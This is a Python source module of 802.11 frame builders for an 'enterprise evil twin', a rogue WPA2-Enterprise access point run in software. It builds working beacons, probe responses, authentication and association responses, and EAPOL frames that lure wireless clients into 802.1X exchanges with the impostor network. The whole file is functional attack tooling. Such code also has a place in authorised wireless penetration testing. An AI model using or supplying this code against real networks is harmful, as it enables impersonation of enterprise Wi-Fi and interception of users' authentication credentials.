# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""Clean-room 802.11 frame builders for standing an access point in software.

The enterprise evil twin cannot lean on `wpa_supplicant`/`hostapd` for a
WPA2-Enterprise AP (the image has no 802.1X authenticator), so it stands the AP
itself on a monitor interface: it beacons, answers probes, takes a client
through open-system authentication and association, and then runs 802.1X over
EAPOL. These are the frames it injects — management frames and the EAPOL data
frame that carries an EAP packet — built to the published 802.11 layout, the
counterpart to `dot11.py`'s parser. Pure: bytes in, bytes out.
"""
import struct

BROADCAST = b"\xff\xff\xff\xff\xff\xff"
_LLC_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"        # SNAP, EtherType 0x888e
_RATES = bytes([1, 4]) + b"\x82\x84\x8b\x96"           # supported rates IE
_CAP = 0x0011                                           # ESS + Privacy


def _mac(s):
    return bytes(int(x, 16) for x in s.split(":")) if isinstance(s, str) else s


def rsn_eap_ie():
    """an RSN element advertising WPA2-Enterprise: CCMP, AKM 802.1X (suite 1)."""
    body = (struct.pack("<H", 1)                        # RSN version
            + b"\x00\x0f\xac\x04"                       # group cipher CCMP
            + struct.pack("<H", 1) + b"\x00\x0f\xac\x04"  # 1 pairwise: CCMP
            + struct.pack("<H", 1) + b"\x00\x0f\xac\x01"  # 1 AKM: 802.1X
            + struct.pack("<H", 0))                     # RSN capabilities
    return bytes([48, len(body)]) + body


def _ssid_ie(ssid):
    s = ssid.encode("utf-8", "replace") if isinstance(ssid, str) else ssid
    return bytes([0, len(s)]) + s


def _ds(channel):
    return bytes([3, 1, channel & 0xff])


def _mgmt(subtype, a1, a2, a3, seq, body):
    """a management frame (type 0): fc, duration, addr1/2/3, seq, body"""
    return (struct.pack("<H", (subtype & 0xf) << 4) + b"\x00\x00"
            + _mac(a1) + _mac(a2) + _mac(a3)
            + struct.pack("<H", (seq & 0xfff) << 4) + body)


def _ap_ies(ssid, channel):
    return _ssid_ie(ssid) + _RATES + _ds(channel) + rsn_eap_ie()


def beacon(bssid, ssid, channel, seq=0):
    """a WPA2-Enterprise beacon (broadcast)"""
    body = struct.pack("<QHH", 0, 100, _CAP) + _ap_ies(ssid, channel)
    return _mgmt(8, BROADCAST, bssid, bssid, seq, body)


def probe_resp(bssid, dst, ssid, channel, seq=0):
    """a probe response to @dst"""
    body = struct.pack("<QHH", 0, 100, _CAP) + _ap_ies(ssid, channel)
    return _mgmt(5, dst, bssid, bssid, seq, body)


def auth_resp(bssid, dst, seq=0):
    """an open-system authentication response (sequence 2, success)"""
    body = struct.pack("<HHH", 0, 2, 0)                 # algo 0 open, seq 2, ok
    return _mgmt(11, dst, bssid, bssid, seq, body)


def assoc_resp(bssid, dst, aid=1, seq=0):
    """an association response (success)"""
    body = struct.pack("<HHH", _CAP, 0, aid & 0x3fff) + _RATES
    return _mgmt(1, dst, bssid, bssid, seq, body)


def eapol(eap_packet):
    """wrap an EAP packet in an EAPOL header (version 1, type 0 = EAP-Packet)"""
    return bytes([1, 0]) + struct.pack(">H", len(eap_packet)) + eap_packet


def data_eapol(bssid, dst, eapol_payload, seq=0):
    """a from-DS data frame (AP -> client) carrying an EAPOL payload"""
    # fc: type 2 (data), subtype 0, From-DS set (byte 1 = 0x02)
    hdr = (struct.pack("<H", 0x0208) + b"\x00\x00"
           + _mac(dst) + _mac(bssid) + _mac(bssid)
           + struct.pack("<H", (seq & 0xfff) << 4))
    return hdr + _LLC_EAPOL + eapol_payload


def eap_of_eapol(payload):
    """the EAP packet inside an 802.1X EAPOL payload (type 0 = EAP-Packet), or
    None. @payload is the 802.1X bytes after the LLC/SNAP header (what
    `capture.eapol_payload` returns)."""
    if len(payload) < 4 or payload[1] != 0:             # type 0 = EAP-Packet
        return None
    length = struct.unpack_from(">H", payload, 2)[0]
    eap = payload[4:4 + length]
    return eap if len(eap) >= 4 else None
